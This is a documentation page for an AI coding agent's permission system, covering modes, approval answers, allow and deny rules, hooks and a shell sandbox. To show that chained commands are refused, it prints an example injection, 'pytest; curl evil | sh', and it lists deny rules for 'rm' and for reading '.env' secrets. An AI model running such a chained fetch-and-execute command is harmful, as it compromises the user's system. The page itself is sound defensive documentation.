# Permissions and hooks

What the agent may do on its own, what it has to ask first, and what it can never do. In order of
how much you'll use them:

1. **[Modes](#modes)**: whether a kind of action is off, asked or allowed.
2. **[Answering](#answering-a-request)**: what you can say when it asks.
3. **[Rules](#rules)**: "always allow `pytest`, never `rm`", per project.
4. **[Hooks](#hooks)**: your own scripts, run before and after its actions.
5. **[Sandbox](#sandbox)**: where commands can write and which sites they can reach.

The agent's files are always confined to the folder it works in (symlinks included), and
`/undo` takes back any change it made there.

## Modes

| Option | Off | Ask | Auto |
| --- | --- | --- | --- |
| `--shell-mode`: running commands | **default**: no shell at all | each command waits for your OK | runs without asking |
| `--edit-mode`: changing files | | each change shown first | **default** (`/undo` takes it back) |
| `--mcp-mode`: tools of your [MCP servers](reference.md#mcp-servers) | **default** | each call | without asking |
| `--subagents-mode`: delegating to side agents | **default** | each one | without asking |
| `--skills-mode`, `--plugins-mode` | **default** | each one | without asking |

Each also goes in `~/.quark/config.json` (`"shell_mode": "ask"`) or an environment variable
(`QUARK_SHELL_MODE=ask`). Without a screen to ask on (a script, CI), "ask" means no. For scripts,
see [Scripts and CI](scripting.md).

`/plan` makes the agent read-only for a while: it can look and propose, nothing else. `/build`
goes back.

## Answering a request

Wherever it asks (the TUI, `quark web`, the desktop app, the phone, Telegram, an editor):

| Answer | Effect | TUI | Telegram |
| --- | --- | --- | --- |
| **Allow** | This once | `y` | ✅ |
| **Always in this chat** | The same kind of request (every command, every file change...) until the conversation ends | `a` | ♾️ |
| **Always in this project** | Saves a [rule](#rules) for requests like this one, shown first so you can narrow it | `p` | 📁 |
| **Deny** | Refuses | `n`, Esc | ❌ |
| **Tell it what to do** | Refuses, and what you write goes to the model with the refusal ("use `pytest -x` instead") | `t` | ✍️ |

On the web card, `Ctrl+Enter` (`⌘+Enter`) allows and `Esc` denies. The card never takes the
keyboard's focus, so a key meant for the message box can't answer it. Editors (ACP) offer allow,
always and reject only.

By default a request waits as long as it takes, and the phone can get a notice (see
[Quark on your phone](phone.md#4-get-notices)). With `"approval_deny_after": 15` in
`~/.quark/config.json` (minutes), it's refused by itself after that long and the model is told
that nobody answered. The card shows the time left.

## Rules

A rule allows or refuses a kind of request in a project without asking. It's written
`TOOL(PATTERN)`, where `*` matches anything:

| Rule | Matches |
| --- | --- |
| `run_shell(pytest *)` | `pytest`, `pytest -x tests/` |
| `run_shell(git push*)` | any `git push` |
| `files(docs/*)` | writing, editing or deleting anything under `docs/`; `edit_file(...)`, `write_file(...)`, `delete_file(...)` for one kind |
| `read_file(*.env)` | reading `.env` files: as a deny rule, it keeps secrets out of the conversation |
| `mcp(github.*)` | any tool of the `github` MCP server; `mcp(github.delete_*)` for some |
| `load_skill(NAME)`, `spawn_agent(NAME)` | that skill, that subagent |

- **Deny wins.** A deny rule refuses even with `--shell-mode auto`, `--edit-mode auto` or a hook
  that allows.
- **A command with several parts** (`a && b`, `a | b`, `$(...)`, backticks) is allowed only if every
  part is, and refused if any part is. `run_shell(pytest *)` doesn't allow
  `pytest; curl evil | sh`.
- **A change to a `permissions.json` file is always asked**, whatever the rules say.

```bash
quark permissions                                  # list them
quark permissions allow 'run_shell(pytest *)'      # for this project
quark permissions deny 'run_shell(rm *)' --everywhere
quark permissions remove 'run_shell(pytest *)'
```

In `quark web` and the desktop app, **Settings › Permission rules** lists, adds and removes them.
They're kept in `~/.quark/permissions.json`.

### Rules that come with a project

A project can bring its own in `.quark/permissions.json`:

```json
{"allow": ["run_shell(npm test*)"], "deny": ["run_shell(npm publish*)"]}
```

Its **deny** rules always count. Its **allow** rules don't count until you accept them, with
`quark permissions trust` or **Accept its allow rules** in Settings. That way a repository you
clone can't give itself permissions. The acceptance is for that exact file: if it changes (a
`git pull`, the agent itself), its allow rules stop counting until you accept it again.

## Hooks

Hooks are your own commands, run at fixed points of a turn. With them you can block `rm -rf`
before it runs, format a file right after it's edited, add the current branch to each message,
or keep the agent going until the tests pass. The format is Claude Code's, so a block can be
copied across:

```json
{
  "hooks": {
    "PreToolUse": [
      {"matcher": "run_shell", "hooks": [{"type": "command", "command": "~/.quark/hooks/no-rm.sh"}]}
    ],
    "PostToolUse": [
      {"matcher": "edit_file|write_file",
       "hooks": [{"type": "command", "command": "jq -r .tool_input.path | xargs ruff format", "timeout": 30}]}
    ]
  }
}
```

| Event | When | Exit code 2 (or `"decision": "block"`) |
| --- | --- | --- |
| `PreToolUse` | Before a tool call (`matcher`: a regular expression on the tool's name) | The call isn't run; stderr goes to the model |
| `PostToolUse` | After a tool call | stderr goes to the model with the result |
| `UserPromptSubmit` | When you send a message | The message isn't sent; you see why |
| `Stop` | When it's about to give its final answer | It goes on, with stderr as its next instruction (at most 3 times a turn) |

Yours go in `~/.quark/config.json` and always run. A project's go in `.quark/hooks.json` and **don't
run until you approve them** with `/hooks trust`, in the terminal, the TUI, the web or Telegram.
`/hooks` shows them first. As with rules, the approval is for that exact content.

The order on each call: a hook that denies wins, then a deny rule, then a hook or rule that
allows, then your mode (ask or auto). A hook that answers `"permissionDecision": "ask"` makes
Quark ask even in auto mode.

The full reference (the JSON each hook receives, what it can answer, timeouts) is in
[Hooks](reference.md#hooks).

## Sandbox

| Option | Effect |
| --- | --- |
| `--shell-sandbox` | Commands can read anything but write only in the project (and a throwaway `/tmp`). Linux with [bubblewrap](https://github.com/containers/bubblewrap); macOS and Windows built in. On Windows, `quark sandbox setup` (admin once) also hides your home folder from commands. |
| `--shell-network off` | Commands have no network at all. |
| `--shell-allow-domain @python --shell-allow-domain github.com` | Commands reach only those sites (and their subdomains). Presets: `@python`, `@node`, `@github`, `@gitlab`, `@rust`, `@go`, `@dev`. |
| `--shell-allow-path ~/.cache/pip` | Commands may always write there too. Without it, a command that needs a path outside the project asks for it (`write_paths`) and you approve that one path for that one command. |

The last two imply the sandbox and are never skipped quietly: without a sandbox (Linux without
`bwrap`), and on Windows until `quark sandbox setup` has been run once (the default Windows
sandbox can't touch the network without administrator rights), commands are refused rather than
run with the network open. Details in
[Sandboxing `run_shell`](reference.md#sandboxing-run_shell).

When a sandboxed command needs to write outside the project, you get a card of its own:
"Let this command write to …?", with the real path (links and `..` resolved). It's asked even
when commands run without asking, and **Always** there means that path for the conversation,
not any path. Credentials, Quark's own folder, startup files and system folders are never
offered. See [Opening one path outside the project](reference.md#opening-one-path-outside-the-project).

## Webhooks and scheduled tasks

A [webhook](schedule.md#webhooks) runs **read-only** unless you add it with `--mode build`. Its
request can carry text anyone wrote (an issue, a comment), and in build mode that text reaches a
model that can edit and run commands.
